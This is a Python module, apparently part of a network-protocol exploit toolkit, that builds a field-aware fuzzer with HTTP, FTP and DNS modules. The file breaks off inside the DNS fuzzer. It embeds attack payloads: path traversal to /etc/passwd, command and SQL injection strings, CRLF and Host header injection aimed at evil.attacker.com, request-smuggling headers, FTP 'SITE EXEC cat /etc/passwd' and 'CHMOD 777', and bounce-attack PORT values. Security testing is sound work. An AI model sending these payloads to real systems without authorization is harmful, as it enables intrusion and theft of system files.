#!/usr/bin/env python3
"""
Protocol-Aware Fuzzing Modules
Extension to netproto_exploit_toolkit.py

Based on: "Attacking Network Protocols" by James Forshaw
  Ch2: Capturing Application Traffic (proxy/capture)
  Ch3: Network Protocol Structures (field taxonomy → DSL)
  Ch10: Finding and Exploiting Security Vulnerabilities (mutation strategy)

Architecture:
  ProtocolField subclasses  → declare packet structure (Ch3 field types)
  Packet                    → compose fields, serialize, deserialize, mutate
  ProtocolModule subclasses → HTTP, FTP, DNS, SMTP, generic TLV
  PortForwardProxy          → capture live traffic as seed corpus (Ch2)
  FieldAwareFuzzer          → mutates individual fields, not random bytes

AUTHORIZED USE ONLY.
"""

import socket
import struct
import random
import threading
import time
import os
import io
import copy
import logging
import re
import ssl
from abc import ABC, abstractmethod
from dataclasses import dataclass, field
from typing import Optional, Any, Union, Callable, Dict, List, Tuple
from pathlib import Path

# Import base toolkit (sibling file)
try:
    from netproto_exploit_toolkit import (
        NetClient, FuzzSession, Finding, VulnClass,
        INTEGER_BOUNDARY_VALUES, FORMAT_STRING_PAYLOADS,
        COMMAND_INJECTION_PAYLOADS, SQL_INJECTION_PAYLOADS,
        PATH_TRAVERSAL_PAYLOADS, _ts, _make_crash_finding,
        _analyze_response, _print_progress,
    )
    _BASE_AVAILABLE = True
except ImportError:
    _BASE_AVAILABLE = False
    logging.warning("netproto_exploit_toolkit not found; standalone mode")

# ─────────────────────────────────────────────────────────────────────────────
# PROTOCOL FIELD DSL  (Ch3: Network Protocol Structures)
# ─────────────────────────────────────────────────────────────────────────────

class ProtocolField(ABC):
    """
    Base for all protocol field types. Each field knows how to:
      - pack()   → serialize to bytes
      - unpack() → deserialize from a stream
      - mutate() → generate a list of security-relevant variants
    """

    def __init__(self, name: str):
        self.name = name
        self.value: Any = self.default()

    @abstractmethod
    def default(self) -> Any:
        ...

    @abstractmethod
    def pack(self) -> bytes:
        ...

    @abstractmethod
    def unpack(self, stream: io.BytesIO) -> None:
        ...

    @abstractmethod
    def mutate(self) -> list:
        """Return list of (bytes) mutations for this field."""
        ...

    def clone(self) -> "ProtocolField":
        c = copy.copy(self)
        c.value = self.value
        return c

    def __repr__(self):
        return f"{self.__class__.__name__}({self.name!r}={self.value!r})"


# ── Fixed-width integers (Ch3: Unsigned Integers, Signed Integers) ────────────

class IntField(ProtocolField):
    """
    Fixed-width integer field with configurable endianness and signedness.
    (Ch3: Numeric Data — Unsigned/Signed Integers, Binary Endian)

    fmt: struct format char e.g. '>H' = big-endian uint16
    """
    _BOUNDARY = [
        0, 1, 127, 128, 255, 256,
        0x7FFF, 0x8000, 0xFFFF, 0x10000,
        0x7FFFFFFF, 0x80000000, 0xFFFFFFFF,
    ]

    def __init__(self, name: str, fmt: str, default: int = 0):
        self._fmt = fmt
        self._size = struct.calcsize(fmt)
        self._default = default
        super().__init__(name)

    def default(self) -> int:
        return self._default

    def pack(self) -> bytes:
        val = self.value & ((1 << (self._size * 8)) - 1)
        return struct.pack(self._fmt, val)

    def unpack(self, stream: io.BytesIO) -> None:
        raw = stream.read(self._size)
        if len(raw) == self._size:
            self.value = struct.unpack(self._fmt, raw)[0]

    def mutate(self) -> list:
        mask = (1 << (self._size * 8)) - 1
        results = []
        for b in self._BOUNDARY:
            v = b & mask
            try:
                results.append(struct.pack(self._fmt, v))
            except struct.error:
                pass
        return results


def U8(name: str, default: int = 0)    -> IntField: return IntField(name, "B",  default)
def U16BE(name: str, default: int = 0) -> IntField: return IntField(name, ">H", default)
def U16LE(name: str, default: int = 0) -> IntField: return IntField(name, "<H", default)
def U32BE(name: str, default: int = 0) -> IntField: return IntField(name, ">I", default)
def U32LE(name: str, default: int = 0) -> IntField: return IntField(name, "<I", default)
def U64BE(name: str, default: int = 0) -> IntField: return IntField(name, ">Q", default)
def I16BE(name: str, default: int = 0) -> IntField: return IntField(name, ">h", default)
def I32BE(name: str, default: int = 0) -> IntField: return IntField(name, ">i", default)


# ── 7-bit variable-length integer (Ch3: Variable-Length Integers / Figure 3-3) ─

class VarInt7Field(ProtocolField):
    """
    7-bit variable-length encoding: each byte's MSB signals continuation.
    Used in protocols like .NET Remoting, MQTT, Protocol Buffers.
    (Ch3: Variable-Length Integers)
    """

    def default(self) -> int:
        return 0

    def pack(self) -> bytes:
        return self._encode(self.value)

    @staticmethod
    def _encode(value: int) -> bytes:
        buf = bytearray()
        while True:
            byte = value & 0x7F
            value >>= 7
            if value:
                buf.append(byte | 0x80)
            else:
                buf.append(byte)
                break
        return bytes(buf)

    def unpack(self, stream: io.BytesIO) -> None:
        result, shift = 0, 0
        while True:
            b = stream.read(1)
            if not b:
                break
            byte = b[0]
            result |= (byte & 0x7F) << shift
            shift += 7
            if not (byte & 0x80):
                break
        self.value = result

    def mutate(self) -> list:
        # Overflow: encode more than 5 bytes → overflow 32-bit parser (Ch3 note)
        dangerous = [0, 1, 127, 128, 0x3FFF, 0x4000, 0x1FFFFF,
                     0xFFFFFFF, 0x7FFFFFFF, 0xFFFFFFFF]
        results = [self._encode(v) for v in dangerous]
        # Over-long encoding: encode 0 using 6 bytes (parser may overflow shift)
        results.append(b"\x80\x80\x80\x80\x80\x00")
        return results


# ── String fields (Ch3: Text and Human-Readable Data, Variable Binary Length) ──

class NulStrField(ProtocolField):
    """
    NUL-terminated string. (Ch3: Terminated Data / Figure 3-9)
    Attack surface: buffer overflow when copying without NUL check,
    injection when not escaped before use in commands/queries.
    """
    _INJECTION = (
        FORMAT_STRING_PAYLOADS if _BASE_AVAILABLE else ["%s", "%n", "%08x"]
    ) + (
        COMMAND_INJECTION_PAYLOADS if _BASE_AVAILABLE else ["; id"]
    ) + (
        SQL_INJECTION_PAYLOADS if _BASE_AVAILABLE else ["'"]
    ) + (
        PATH_TRAVERSAL_PAYLOADS if _BASE_AVAILABLE else ["../etc/passwd"]
    )

    def default(self) -> bytes:
        return b""

    def pack(self) -> bytes:
        val = self.value if isinstance(self.value, bytes) else self.value.encode()
        return val.replace(b"\x00", b"") + b"\x00"

    def unpack(self, stream: io.BytesIO) -> None:
        buf = bytearray()
        while True:
            b = stream.read(1)
            if not b or b == b"\x00":
                break
            buf.extend(b)
        self.value = bytes(buf)

    def mutate(self) -> list:
        results = []
        # Injection payloads
        for p in self._INJECTION:
            raw = p if isinstance(p, bytes) else p.encode()
            results.append(raw + b"\x00")
        # Missing NUL terminator (parser reads past end)
        results.append(b"A" * 512)
        # Embedded NUL (string truncation attack)
        results.append(b"admin\x00INJECTED")
        # Overflow lengths
        for sz in [256, 512, 1024, 4096]:
            results.append(b"A" * sz + b"\x00")
        return results


class LenPrefixStrField(ProtocolField):
    """
    Length-prefixed string. (Ch3: Length-Prefixed Data / Figure 3-11)
    len_fmt: struct format for the length prefix (e.g. '>H' for uint16 BE)
    Attack: announce N bytes, send M≠N bytes; signed/unsigned mismatch.
    """

    def __init__(self, name: str, len_fmt: str = ">H", default: bytes = b""):
        self._len_fmt = len_fmt
        self._len_size = struct.calcsize(len_fmt)
        self._default = default
        super().__init__(name)

    def default(self) -> bytes:
        return self._default

    def pack(self) -> bytes:
        val = self.value if isinstance(self.value, bytes) else self.value.encode()
        try:
            return struct.pack(self._len_fmt, len(val)) + val
        except struct.error:
            return b"\x00" * self._len_size + val

    def unpack(self, stream: io.BytesIO) -> None:
        raw_len = stream.read(self._len_size)
        if len(raw_len) == self._len_size:
            length = struct.unpack(self._len_fmt, raw_len)[0]
            self.value = stream.read(length)

    def mutate(self) -> list:
        results = []
        mask = (1 << (self._len_size * 8)) - 1
        # Announced length larger than actual body → over-read
        for bad_len in [0xFF, 0xFFFF, 0x7FFFFFFF, 0xFFFFFFFF]:
            try:
                hdr = struct.pack(self._len_fmt, bad_len & mask)
                results.append(hdr + b"A" * 8)     # body << announced
            except struct.error:
                pass
        # Length=0, non-empty body
        results.append(struct.pack(self._len_fmt, 0) + b"AAAA")
        # Negative length as signed int (triggers signed/unsigned confusion)
        try:
            results.append(struct.pack(self._len_fmt, 0x80000000 & mask) + b"A" * 4)
        except struct.error:
            pass
        # Injection in body
        for p in [b"' OR '1'='1\x00", b"; id\x00", b"../etc/passwd\x00"]:
            try:
                results.append(struct.pack(self._len_fmt, len(p)) + p)
            except struct.error:
                pass
        return results


class PaddedStrField(ProtocolField):
    """
    Fixed-size padded string. (Ch3: Padded Data / Figure 3-13)
    Attack: overlong input, embedded padding byte, off-by-one.
    """

    def __init__(self, name: str, size: int, pad_byte: bytes = b"\x00",
                 default: bytes = b""):
        self._size = size
        self._pad = pad_byte[0] if pad_byte else 0
        self._default = default
        super().__init__(name)

    def default(self) -> bytes:
        return self._default

    def pack(self) -> bytes:
        val = self.value if isinstance(self.value, bytes) else self.value.encode()
        val = val[:self._size]
        return val + bytes([self._pad] * (self._size - len(val)))

    def unpack(self, stream: io.BytesIO) -> None:
        self.value = stream.read(self._size).rstrip(bytes([self._pad]))

    def mutate(self) -> list:
        results = []
        # Exactly the field size (no terminator)
        results.append(b"A" * self._size)
        # One byte over (off-by-one)
        results.append(b"A" * (self._size + 1))
        # Embedded pad byte (parser reads past it)
        results.append(b"A" * (self._size // 2) + bytes([self._pad]) + b"B" * (self._size // 2 - 1))
        # Injection payloads truncated to field size
        for p in [b"' OR 1=1--", b"; id #", b"../../../etc/passwd"]:
            results.append((p + bytes([self._pad]) * self._size)[:self._size])
        return results


# ── Bit flags (Ch3: Bit Flags) ────────────────────────────────────────────────

class BitFlagsField(ProtocolField):
    """
    Single-byte bit flags field. (Ch3: Bit Flags)
    bits_def: dict of {bit_position: flag_name}
    Attack: all bits set, reserved bits set, invalid combinations.
    """

    def __init__(self, name: str, bits_def: Optional[dict] = None):
        self._bits = bits_def or {}
        super().__init__(name)

    def default(self) -> int:
        return 0

    def pack(self) -> bytes:
        return bytes([self.value & 0xFF])

    def unpack(self, stream: io.BytesIO) -> None:
        b = stream.read(1)
        self.value = b[0] if b else 0

    def flag_set(self, bit: int) -> bool:
        return bool(self.value & (1 << bit))

    def mutate(self) -> list:
        results = [
            b"\xFF",  # all bits set (reserved bits active)
            b"\x00",  # all bits clear
        ]
        # Toggle each defined flag individually
        for bit in self._bits:
            results.append(bytes([1 << bit]))
        # Undefined/reserved bit combos
        defined_mask = sum(1 << b for b in self._bits)
        results.append(bytes([~defined_mask & 0xFF]))  # only reserved bits
        return results


# ── TLV (Ch3: Tag, Length, Value Pattern) ────────────────────────────────────

class TLVField(ProtocolField):
    """
    Tag-Length-Value structure. (Ch3: Tag, Length, Value Pattern)
    tag_fmt: struct fmt for tag  (e.g. 'B' for 1-byte tag)
    len_fmt: struct fmt for length
    known_tags: {tag_value: name} — tags NOT in this dict are "unknown"
    Attack: unknown/reserved tags, length mismatch, nested TLV confusion.
    """

    def __init__(self, name: str, tag: int, value: bytes = b"",
                 tag_fmt: str = "B", len_fmt: str = ">H",
                 known_tags: Optional[dict] = None):
        self._tag = tag
        self._tag_fmt = tag_fmt
        self._len_fmt = len_fmt
        self._tag_size = struct.calcsize(tag_fmt)
        self._len_size = struct.calcsize(len_fmt)
        self._known = known_tags or {}
        self._val_bytes = value
        super().__init__(name)

    def default(self) -> bytes:
        return self._val_bytes

    def pack(self) -> bytes:
        val = self.value if isinstance(self.value, bytes) else self.value.encode()
        tag_b = struct.pack(self._tag_fmt, self._tag)
        len_b = struct.pack(self._len_fmt, len(val))
        return tag_b + len_b + val

    def unpack(self, stream: io.BytesIO) -> None:
        tag_raw = stream.read(self._tag_size)
        len_raw = stream.read(self._len_size)
        if len(tag_raw) == self._tag_size and len(len_raw) == self._len_size:
            length = struct.unpack(self._len_fmt, len_raw)[0]
            self.value = stream.read(length)

    def mutate(self) -> list:
        results = []
        tag_size = struct.calcsize(self._tag_fmt)
        len_mask = (1 << (self._len_size * 8)) - 1

        # Unknown/reserved tags (not in known_tags)
        used_tags = set(self._known.keys())
        for candidate in range(0, 256):
            if candidate not in used_tags:
                tag_b = struct.pack(self._tag_fmt, candidate & ((1 << tag_size * 8) - 1))
                len_b = struct.pack(self._len_fmt, 4)
                results.append(tag_b + len_b + b"AAAA")
                if len(results) >= 8:
                    break

        # Length mismatch: announced > actual
        for bad_len in [0xFFFF, 0x7FFF, 0x1000]:
            tag_b = struct.pack(self._tag_fmt, self._tag)
            try:
                len_b = struct.pack(self._len_fmt, bad_len & len_mask)
                results.append(tag_b + len_b + b"\x41" * 8)
            except struct.error:
                pass

        # Zero-length value
        tag_b = struct.pack(self._tag_fmt, self._tag)
        results.append(tag_b + struct.pack(self._len_fmt, 0))

        return results


# ── Raw bytes ─────────────────────────────────────────────────────────────────

class RawField(ProtocolField):
    """Fixed or variable raw bytes — a catch-all for unstructured fields."""

    def __init__(self, name: str, size: Optional[int] = None,
                 default: bytes = b""):
        self._size = size
        self._default = default
        super().__init__(name)

    def default(self) -> bytes:
        return self._default

    def pack(self) -> bytes:
        val = self.value if isinstance(self.value, bytes) else self.value.encode()
        if self._size:
            val = val[:self._size].ljust(self._size, b"\x00")
        return val

    def unpack(self, stream: io.BytesIO) -> None:
        self.value = stream.read(self._size) if self._size else stream.read()

    def mutate(self) -> list:
        sz = self._size or 64
        return [
            b"\x00" * sz,
            b"\xFF" * sz,
            b"\x41" * sz,
            os.urandom(sz),
        ]


# ─────────────────────────────────────────────────────────────────────────────
# PACKET  — compose fields into a protocol packet
# ─────────────────────────────────────────────────────────────────────────────

class Packet:
    """
    Ordered collection of ProtocolFields. Can serialize to bytes, parse from
    bytes, and generate all single-field mutations for fuzzing.

    Single-field mutation = change exactly one field at a time, keeping the
    rest valid. This localizes the effect and avoids the parser rejecting the
    packet before reaching the vulnerable field. (Ch10: mutation fuzzer design)
    """

    def __init__(self, name: str, *fields: ProtocolField):
        self.name = name
        self.fields: list[ProtocolField] = list(fields)
        self._field_map = {f.name: f for f in self.fields}

    def set(self, name: str, value: Any) -> "Packet":
        self._field_map[name].value = value
        return self

    def get(self, name: str) -> Any:
        return self._field_map[name].value

    def build(self) -> bytes:
        return b"".join(f.pack() for f in self.fields)

    def parse(self, data: bytes) -> "Packet":
        stream = io.BytesIO(data)
        for f in self.fields:
            f.unpack(stream)
        return self

    def field_mutations(self) -> list:
        """
        Generate one mutated packet per (field, mutation_variant) pair.
        Returns list of (field_name, variant_index, mutated_packet_bytes).
        """
        results = []
        base_parts = [f.pack() for f in self.fields]
        for i, fld in enumerate(self.fields):
            for j, mut_bytes in enumerate(fld.mutate()):
                parts = base_parts[:]
                parts[i] = mut_bytes
                results.append((fld.name, j, b"".join(parts)))
        return results

    def clone(self) -> "Packet":
        new_pkt = Packet(self.name)
        new_pkt.fields = [f.clone() for f in self.fields]
        new_pkt._field_map = {f.name: f for f in new_pkt.fields}
        return new_pkt

    def __repr__(self) -> str:
        parts = ", ".join(f"{f.name}={f.value!r}" for f in self.fields)
        return f"Packet({self.name!r}, {parts})"


# ─────────────────────────────────────────────────────────────────────────────
# FIELD-AWARE FUZZER
# ─────────────────────────────────────────────────────────────────────────────

class FieldAwareFuzzer:
    """
    Fuzzes by mutating one field at a time in a valid base packet.
    This is far more effective than random bit-flipping because:
      - The packet passes structural validation, reaching deeper parser code
      - Each crash is tied to a specific field, making triage trivial
      - Integer fields hit boundary values; string fields hit injection payloads
    """

    def __init__(self, client: "NetClient", base_packet: Packet):
        self.client = client
        self.base = base_packet

    def run(self, session: "FuzzSession",
            on_finding=None) -> list:
        mutations = self.base.field_mutations()
        findings = []
        logging.info(f"[FieldFuzzer] {len(mutations)} field mutations for "
                     f"packet '{self.base.name}'")

        for i, (field_name, variant, payload) in enumerate(mutations):
            session.total_cases += 1
            response = self.client.send_and_receive(payload)

            if response is None:
                if _BASE_AVAILABLE:
                    f = _make_crash_finding(
                        self.client, payload, b"",
                        f"Crash mutating field '{field_name}' variant {variant}",
                        VulnClass.MEMORY_CORRUPTION,
                    )
                    findings.append(f)
                    session.findings.append(f)
                    if on_finding:
                        on_finding(f)
                else:
                    findings.append({"field": field_name, "payload": payload.hex()})
                session.crashes += 1
                time.sleep(1.5)
            elif response and _BASE_AVAILABLE:
                f = _analyze_response(self.client, payload, response)
                if f:
                    f.description = (
                        f"Info leak mutating field '{field_name}': " + f.description
                    )
                    findings.append(f)
                    session.findings.append(f)
                    if on_finding:
                        on_finding(f)

            _print_progress(i + 1, len(mutations), session)

        return findings


# ─────────────────────────────────────────────────────────────────────────────
# PROTOCOL MODULES
# ─────────────────────────────────────────────────────────────────────────────

class ProtocolModule(ABC):
    """Base for all protocol-specific modules."""

    def __init__(self, host: str, port: int, timeout: float = 5.0):
        self.host = host
        self.port = port
        self.timeout = timeout

    @abstractmethod
    def handshake(self, sock: socket.socket) -> bool:
        """Perform any required connection setup."""
        ...

    @abstractmethod
    def base_packets(self) -> list:
        """Return list of Packet objects covering the main protocol flows."""
        ...

    def _connect(self) -> Optional[socket.socket]:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(self.timeout)
            s.connect((self.host, self.port))
            return s
        except (socket.error, ConnectionRefusedError):
            return None

    def send_packet(self, pkt: Packet) -> Optional[bytes]:
        s = self._connect()
        if not s:
            return None
        try:
            if not self.handshake(s):
                return None
            s.sendall(pkt.build())
            chunks = []
            s.settimeout(2.0)
            try:
                while True:
                    c = s.recv(4096)
                    if not c:
                        break
                    chunks.append(c)
            except socket.timeout:
                pass
            return b"".join(chunks)
        except (socket.error, BrokenPipeError):
            return None
        finally:
            try:
                s.close()
            except Exception:
                pass

    def fuzz_all(self, session: "FuzzSession") -> list:
        findings = []
        if not _BASE_AVAILABLE:
            logging.error("Base toolkit required for full fuzzing")
            return findings
        client = NetClient(self.host, self.port, self.timeout)
        for base_pkt in self.base_packets():
            fuzzer = FieldAwareFuzzer(client, base_pkt)
            findings += fuzzer.run(session)
        return findings


# ── HTTP/1.1 Module ───────────────────────────────────────────────────────────

class HTTPModule(ProtocolModule):
    """
    HTTP/1.1 protocol-aware fuzzer.
    Field structure (text protocol):
      Method SP Path SP Version CRLF
      Header: Value CRLF ...
      CRLF
      [Body]

    Key attack surfaces (Ch9):
      - Path: path traversal, canonicalization bypass
      - Headers: injection, overflow, integer issues in Content-Length
      - Body: SQL injection, command injection, format strings
      - Method: unknown verbs, method override headers
    """

    def __init__(self, host: str, port: int = 80,
                 timeout: float = 5.0, use_tls: bool = False,
                 vhost: Optional[str] = None):
        super().__init__(host, port, timeout)
        self.vhost = vhost or host
        self.use_tls = use_tls

    def handshake(self, sock: socket.socket) -> bool:
        return True  # HTTP has no binary handshake

    def _build_request(self, method: str = "GET", path: str = "/",
                       headers: Optional[dict] = None,
                       body: bytes = b"") -> bytes:
        hdrs = {
            "Host": self.vhost,
            "User-Agent": "Mozilla/5.0 (SecurityResearch)",
            "Accept": "*/*",
            "Connection": "close",
        }
        if headers:
            hdrs.update(headers)
        if body:
            hdrs["Content-Length"] = str(len(body))

        lines = [f"{method} {path} HTTP/1.1"]
        for k, v in hdrs.items():
            lines.append(f"{k}: {v}")
        lines.append("")
        lines.append("")
        return "\r\n".join(lines).encode() + body

    def base_packets(self) -> list:
        """
        Build Packet objects for each HTTP request type.
        We model HTTP as a RawField per logical element so the field
        fuzzer can mutate paths, headers, and body independently.
        """
        packets = []

        # GET with fuzzable path
        for path in ["/", "/index.html", "/api/v1/data", "/admin"]:
            pkt = Packet(
                f"HTTP_GET_{path.replace('/','_')}",
                NulStrField("method"),
                NulStrField("path"),
                NulStrField("version"),
            )
            pkt.set("method", "GET")
            pkt.set("path", path)
            pkt.set("version", "HTTP/1.1")
            packets.append(pkt)

        # POST with fuzzable body
        pkt = Packet(
            "HTTP_POST_body",
            NulStrField("method"),
            NulStrField("path"),
            LenPrefixStrField("body_len", ">I"),
            NulStrField("body"),
        )
        pkt.set("method", "POST")
        pkt.set("path", "/api/v1/login")
        pkt.set("body", b'{"username":"admin","password":"admin"}')
        packets.append(pkt)

        return packets

    def send_raw(self, method: str, path: str,
                 headers: Optional[dict] = None,
                 body: bytes = b"") -> Optional[bytes]:
        raw = self._build_request(method, path, headers, body)
        s = self._connect()
        if not s:
            return None
        try:
            s.sendall(raw)
            chunks = []
            s.settimeout(3.0)
            try:
                while True:
                    c = s.recv(4096)
                    if not c:
                        break
                    chunks.append(c)
            except socket.timeout:
                pass
            return b"".join(chunks)
        except socket.error:
            return None
        finally:
            try:
                s.close()
            except Exception:
                pass

    def fuzz_paths(self, session: "FuzzSession") -> list:
        """Fuzz path component with path traversal, injection payloads."""
        findings = []
        all_paths = PATH_TRAVERSAL_PAYLOADS if _BASE_AVAILABLE else ["../etc/passwd"]
        all_paths += [
            "/." * 50 + "/etc/passwd",    # long dot traversal
            "/%2e%2e/" * 10 + "etc/passwd",
            "/api/" + "A" * 8192,         # path buffer overflow
            "/%00/etc/passwd",             # NUL byte injection
        ]
        logging.info(f"[HTTP] Fuzzing {len(all_paths)} path variants")
        for i, path in enumerate(all_paths):
            resp = self.send_raw("GET", path)
            session.total_cases += 1
            if resp is None:
                session.crashes += 1
                time.sleep(1)
            elif _BASE_AVAILABLE:
                f = _analyze_response(
                    NetClient(self.host, self.port),
                    path.encode(), resp
                )
                if f:
                    findings.append(f)
                    session.findings.append(f)
            _print_progress(i + 1, len(all_paths), session)
        return findings

    def fuzz_headers(self, session: "FuzzSession") -> list:
        """Fuzz HTTP headers: overflow, injection, integer issues."""
        findings = []
        header_cases = [
            # Content-Length integer confusion (Ch9: Integer Overflows)
            {"Content-Length": "99999999999"},
            {"Content-Length": "-1"},
            {"Content-Length": "0xFF"},
            {"Content-Length": str(0x7FFFFFFF)},
            # Header injection (CRLF injection)
            {"X-Custom": "value\r\nX-Injected: evil"},
            {"X-Custom": "value\r\n\r\nHTTP/1.1 200 OK\r\n"},
            # Huge header value (buffer overflow)
            {"X-Overflow": "A" * 8192},
            # Format string in header
            {"X-Format": "%s%s%s%s%n%n"},
            # Host header injection
            {"Host": "evil.attacker.com"},
            {"Host": f"{self.vhost}@evil.attacker.com"},
            # Transfer-Encoding confusion (HTTP request smuggling)
            {"Transfer-Encoding": "chunked", "Content-Length": "4"},
            {"Transfer-Encoding": "chunked , identity"},
            {"X-Transfer-Encoding": "chunked"},
        ]
        logging.info(f"[HTTP] Fuzzing {len(header_cases)} header cases")
        for i, hdrs in enumerate(header_cases):
            resp = self.send_raw("GET", "/", headers=hdrs)
            session.total_cases += 1
            if resp is None:
                session.crashes += 1
                time.sleep(1)
            elif _BASE_AVAILABLE:
                f = _analyze_response(
                    NetClient(self.host, self.port),
                    str(hdrs).encode(), resp
                )
                if f:
                    findings.append(f)
                    session.findings.append(f)
            _print_progress(i + 1, len(header_cases), session)
        return findings

    def fuzz_methods(self, session: "FuzzSession") -> list:
        """Test non-standard and dangerous HTTP methods."""
        methods = [
            "OPTIONS", "PUT", "DELETE", "PATCH", "TRACE", "CONNECT",
            "HEAD", "PROPFIND", "PROPPATCH", "MKCOL", "COPY", "MOVE",
            "LOCK", "UNLOCK", "SEARCH",
            "A" * 256,    # overflow
            "GET\r\nX-Injected: evil",  # CRLF in method
        ]
        findings = []
        for i, method in enumerate(methods):
            resp = self.send_raw(method, "/")
            session.total_cases += 1
            if resp is None:
                session.crashes += 1
                time.sleep(1)
            _print_progress(i + 1, len(methods), session)
        return findings

    def full_fuzz(self, session: "FuzzSession") -> list:
        findings = []
        findings += self.fuzz_paths(session)
        findings += self.fuzz_headers(session)
        findings += self.fuzz_methods(session)
        return findings


# ── FTP Module ────────────────────────────────────────────────────────────────

class FTPModule(ProtocolModule):
    """
    FTP protocol-aware fuzzer. (text command protocol)
    FTP is a good bug bounty target: many implementations are C/C++,
    and the protocol has complex state (auth, passive mode, file transfer).

    Structure: COMMAND[ argument]\r\n → NNN Response text\r\n
    Attack surfaces: USER/PASS overflow, path traversal in RETR/STOR/CWD,
    format strings in SITE commands, integer overflow in PORT.
    """

    def handshake(self, sock: socket.socket) -> bool:
        try:
            banner = sock.recv(1024)
            return banner.startswith(b"220")
        except socket.error:
            return False

    def _recv_response(self, sock: socket.socket) -> bytes:
        try:
            sock.settimeout(3.0)
            data = b""
            while True:
                chunk = sock.recv(1024)
                if not chunk:
                    break
                data += chunk
                # Multi-line responses end with "NNN " (space not dash)
                lines = data.split(b"\r\n")
                for line in lines:
                    if len(line) >= 4 and line[3:4] == b" ":
                        return data
        except socket.timeout:
            pass
        return data

    def _send_cmd(self, sock: socket.socket, cmd: str) -> bytes:
        sock.sendall((cmd + "\r\n").encode())
        return self._recv_response(sock)

    def base_packets(self) -> list:
        """FTP commands as Packet objects."""
        return [
            Packet("FTP_USER",
                   NulStrField("cmd"),
                   NulStrField("arg")),
            Packet("FTP_RETR",
                   NulStrField("cmd"),
                   NulStrField("path")),
            Packet("FTP_STOR",
                   NulStrField("cmd"),
                   NulStrField("path")),
        ]

    def fuzz_commands(self, username: str = "anonymous",
                      password: str = "test@test.com",
                      session: Optional["FuzzSession"] = None) -> list:
        """
        Authenticated FTP command fuzzer.
        Tests: overflow in filenames, path traversal, format strings.
        """
        findings = []

        path_payloads = (PATH_TRAVERSAL_PAYLOADS if _BASE_AVAILABLE
                         else ["../etc/passwd"]) + [
            "A" * 256, "A" * 1024, "A" * 4096,
            "%s" * 20, "%n" * 10,
        ]

        fuzz_commands = [
            ("USER", path_payloads),
            ("PASS", path_payloads[:8]),
            ("CWD",  path_payloads),
            ("RETR", path_payloads),
            ("STOR", path_payloads),
            ("MKD",  path_payloads[:8]),
            ("DELE", path_payloads[:8]),
            ("SITE", [
                "EXEC id",
                "EXEC cat /etc/passwd",
                "CHMOD 777 /etc/passwd",
                "SITE " + "A" * 512,
            ]),
            ("PORT", [
                # Bounce attack / SSRF via PORT command
                "127,0,0,1,0,21",
                "192,168,0,1,0,21",
                "0,0,0,0,255,255",
                "A" * 100,
            ]),
        ]

        total = sum(len(v) for _, v in fuzz_commands)
        count = 0

        for cmd, payloads in fuzz_commands:
            for payload in payloads:
                s = self._connect()
                if not s:
                    continue
                try:
                    # Login
                    self._recv_response(s)  # banner
                    self._send_cmd(s, f"USER {username}")
                    self._send_cmd(s, f"PASS {password}")
                    # Send fuzz command
                    resp = self._send_cmd(s, f"{cmd} {payload}")
                    if session:
                        session.total_cases += 1
                    if not resp:
                        if session:
                            session.crashes += 1
                        logging.warning(f"[FTP] Crash: {cmd} {payload[:32]!r}")
                        time.sleep(1)
                    elif _BASE_AVAILABLE and session:
                        client = NetClient(self.host, self.port)
                        f = _analyze_response(client,
                                              f"{cmd} {payload}".encode(), resp)
                        if f:
                            findings.append(f)
                            session.findings.append(f)
                except (socket.error, BrokenPipeError):
                    if session:
                        session.crashes += 1
                finally:
                    try:
                        s.close()
                    except Exception:
                        pass
                count += 1
                if session:
                    _print_progress(count, total, session)

        return findings


# ── DNS Module ────────────────────────────────────────────────────────────────

class DNSModule(ProtocolModule):
    """
    DNS protocol-aware fuzzer (binary, UDP primarily).
    DNS uses a TLV-like label encoding for names and RR structures.

    Header structure (Ch3 example of fixed binary fields):
      ID(16) FLAGS(16) QDCOUNT(16) ANCOUNT(16) NSCOUNT(16) ARCOUNT(16)
    Question section: qname labels + QTYPE(16) + QCLASS(16)

    Attack: label length overflow, compression pointer loops, QTYPE overflow,
    EDNS0 buffer size abuse, integer issues in record counts.
    """

    # DNS flag bit positions
    QR_BIT   = 0x8000
    OPCODE   = 0x7800
    AA_BIT   = 0x0400
    TC_BIT   = 0x0200
    RD_BIT   = 0x0100
    RA_BIT   = 0x0080
    RCODE    = 0x000F

    def __init__(self, host: str, port: int = 53, timeout: float = 3.0):
        super().__init__(host, port, timeout)

    def handshake(self, sock: socket.socket) -> bool:
        return True

    def base_packets(self) -> list:
        return [
            Packet("DNS_QUERY",
                   U16BE("id", 0x1337),
                   BitFlagsField("flags"),
                   U16BE("qdcount", 1),
                   U16BE("ancount", 0),
                   U16BE("nscount", 0),
                   U16BE("arcount", 0),
                   RawField("question"))
        ]

    @staticmethod
    def _encode_name(name: str) -> bytes:
        """Encode DNS name to wire format labels."""
        buf = b""
        for label in name.rstrip(".").split("."):
            enc = label.encode()
            buf += bytes([len(enc)]) + enc
        return buf + b"\x00"

    def _build_query(self, name: str, qtype: int = 1, txid: int = 0x1337,
                     flags: int = 0x0100, extra_data: bytes = b"") -> bytes:
        header = struct.pack(">HHHHHH",
                             txid, flags, 1, 0, 0, 0)
        question = self._encode_name(name) + struct.pack(">HH", qtype, 1)
        return header + question + extra_data

    def send_udp(self, data: bytes) -> Optional[bytes]:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(self.timeout)
            s.sendto(data, (self.host, self.port))
            return s.recv(65535)
        except socket.timeout:
            return b""
        except socket.error:
            return None
        finally:
            try:
                s.close()
            except Exception:
                pass

    def fuzz(self, session: "FuzzSession") -> list:
        findings = []
        fuzz_cases = []

        # 1. Malformed label lengths (Ch3: terminated data)
        for label_len in [0x3F, 0x40, 0x7F, 0xBF, 0xC0, 0xFF]:
            hdr = struct.pack(">HHHHHH", 0x1337, 0x0100, 1, 0, 0, 0)
            question = bytes([label_len]) + b"A" * 63 + b"\x00" + struct.pack(">HH", 1, 1)
            fuzz_cases.append(("label_len_0x{:02X}".format(label_len), hdr + question))

        # 2. Compression pointer loop (Ch3: TLV / recursive structures)
        hdr = struct.pack(">HHHHHH", 0x1337, 0x0100, 1, 0, 0, 0)
        # Pointer to offset 0 = infinite loop
        compressed = b"\xC0\x00" + struct.pack(">HH", 1, 1)
        fuzz_cases.append(("ptr_loop", hdr + compressed))

        # 3. QTYPE integer boundary values
        for qtype in [0, 0x7FFF, 0x8000, 0xFFFF, 255, 256]:
            q = self._build_query("example.com", qtype=qtype)
            fuzz_cases.append((f"qtype_0x{qtype:04X}", q))

